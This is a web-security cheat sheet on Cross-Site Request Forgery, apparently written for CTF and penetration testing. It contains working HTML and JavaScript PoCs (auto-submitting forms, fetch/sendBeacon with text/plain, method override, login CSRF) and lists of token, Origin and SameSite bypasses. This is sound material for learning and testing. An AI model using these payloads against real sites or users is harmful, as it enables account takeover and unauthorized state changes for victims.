# CSRF

Cross-Site Request Forgery makes a victim's browser send an authenticated state-changing request to another site. The browser attaches the victim's cookies automatically; the attacker only needs the request to look cross-site or same-site enough to pass cookie and origin checks.

Use this page when a sensitive action lacks a CSRF token, accepts simple content types, or relies only on `SameSite` cookies. For OAuth `state` issues see [Auth](auth.md), and for CORS/postMessage/clickjacking see [Browser Security](browser-security.md).

## Quick Checks

Find state-changing requests:

```text
POST /change-email
POST /change-password
POST /api/user/update
POST /admin/users/1/role
POST /2fa/disable
PUT /api/profile
PATCH /api/account
DELETE /api/session
GET /delete?id=1          # state change on GET is immediately CSRF-able
```

For each request check:

- Is authentication cookie-based? Bearer tokens in JS/localStorage are not sent automatically, so they are not classic CSRF targets unless stored in a cookie or exposed via CORS/XSS.
- What is the `SameSite` attribute on the session cookie?
- Does the server require a CSRF token, `Origin`, or `Referer`?
- Which `Content-Type` values does the endpoint accept?
- Can GET, `_method`, or a form submission reach the same handler?

```bash
curl -si http://HOST/ | grep -i set-cookie
```

```text
Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax
```

## Standard PoCs

Auto-submitting form:

```html
<form action="https://HOST/change-email" method="POST">
  <input name="email" value="attacker@example.com">
  <input type="submit">
</form>
<script>document.forms[0].submit()</script>
```

Hidden iframe target (keeps the victim on the attacker page):

```html
<iframe name=x style="display:none"></iframe>
<form action="https://HOST/change-email" method="POST" target=x>
  <input name="email" value="attacker@example.com">
</form>
<script>document.forms[0].submit()</script>
```

GET request:

```html
<img src="https://HOST/delete-account?id=1">
<script>location = "https://HOST/action?x=1"</script>
```

`fetch` with a simple content type:

```html
<script>
fetch("https://HOST/api/change-email", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: JSON.stringify({email: "attacker@example.com"})
})
</script>
```

`text/plain` avoids a CORS preflight. It works when the backend parses JSON regardless of `Content-Type`.

`sendBeacon` when `fetch` is blocked:

```html
<script>
navigator.sendBeacon(
  "https://HOST/api/change-email",
  new Blob([JSON.stringify({email:"attacker@example.com"})], {type:"text/plain"})
)
</script>
```

JSON body using a form (`enctype="text/plain"`):

```html
<form action="https://HOST/api/change-email" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@example.com","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

Method override:

```html
<form action="https://HOST/api/user" method="POST">
  <input name="_method" value="DELETE">
  <input name="id" value="1">
</form>
<script>document.forms[0].submit()</script>
```

Other content types worth trying:

```html
<form action="https://HOST/api/change-email" method="POST" enctype="multipart/form-data">
  <input name="email" value="attacker@example.com">
</form>
```

If the endpoint accepts multipart, a form can send it without preflight even when JSON is rejected.

## CSRF Token Bypasses

Try each token check independently:

```text
remove token parameter/header
empty token
random/old token from another request
token from another user/session (not session-bound)
reuse token after a successful request
token issued before login, then reused after login
submit valid token in one place and malicious value in another
duplicate parameter: token=valid&token=evil
PUT/PATCH/DELETE or alternate path/method that skips token check
content-type variant that skips middleware
```

Double-submit cookie patterns:

- If the token is compared against a cookie, check whether the server accepts a token from the request body/header even when the cookie is missing.
- Subdomain cookie tossing: if an attacker controls `evil.HOST`, it may be able to set a `Domain=HOST` cookie that creates duplicate cookies and confuses the comparison.
- If the token is readable via a CORS misconfiguration, CSRF protection can be bypassed by fetching the token first.

Origin/Referer checks:

```http
Origin: null
Origin: https://HOST.ATTACKER
Referer: https://ATTACKER/
(remove Origin and Referer)
```

Some apps only check this when the token/header is present, only check one of the two, or match with `contains`/`startsWith`.

## SameSite Bypasses

```text
SameSite=None       sent cross-site; requires Secure
SameSite=Lax        sent on top-level GET navigations only
SameSite=Strict     not sent on cross-site requests
No attribute        often defaulted to Lax by modern browsers
```

Ideas:

- `Lax` still allows top-level GET navigation. Use `window.open("https://HOST/action?x=1")`, a link click, or `location` from the attacker page. If the action accepts GET or method override, this is enough.
- Top-level forms with `method="GET"` carry `Lax` cookies; POST forms do not.
- `SameSite` is site-based, not origin-based. A sibling subdomain (`evil.HOST`) is same-site, and HTTP on the same registrable domain can be same-site. XSS or subdomain takeover removes the barrier.
- Old browser behavior may allow a top-level POST with a newly issued cookie (`Lax+POST` two-minute window); test in the target browser if the CTF bot uses an older Chromium.
- If the app redirects after a top-level GET to a POST handler, test whether the cookie is attached to the final request.
- If a cookie lacks `SameSite` entirely in an older browser, treat it as `None`.

## Login And Logout CSRF

Login CSRF logs the victim into an attacker-controlled account:

```html
<form action="https://HOST/login" method="POST">
  <input name="username" value="attacker_account">
  <input name="password" value="attacker_password">
</form>
<script>document.forms[0].submit()</script>
```

Impact: the victim may save secrets, payment details, or files into the attacker's account, or the attacker can later read them.

Logout CSRF forces the victim off the site:

```html
<img src="https://HOST/logout">
```

Other high-impact actions to test first:

```text
change email / password
disable 2FA
add recovery email / phone
create API key or OAuth token
change role / permissions
transfer funds or place order
delete account
OAuth account linking
```

## Testing Workflow

1. Map all state-changing endpoints and check whether they use cookie auth.
2. Inspect session cookie `SameSite`, `Secure`, `Domain`, and `Path`.
3. Build a form PoC from an external origin and run it with a logged-in victim session.
4. If blocked, isolate which check stopped it: token, `Origin`, `Referer`, `Content-Type`, or `SameSite`.
5. Try token removal/duplication, other-session token, simple content-type variants, method overrides, and top-level GET navigation.
6. Confirm the state change server-side and test whether it can lead to account takeover.

## Tools

- Burp Suite **Engagement tools → Generate CSRF PoC**
- Browser DevTools Network panel to inspect cookies and request content types
- A simple local HTML server or CTF bot URL for testing PoCs
- `curl` to verify server-side state after each test

## References

- [PortSwigger: CSRF](https://portswigger.net/web-security/csrf)
- [OWASP: CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN: SameSite cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies#samesite_attribute)
- [HackTricks: CSRF](https://book.hacktricks.wiki/en/pentesting-web/csrf-cross-site-request-forgery.html)
- [PayloadsAllTheThings: CSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSRF%20Injection)
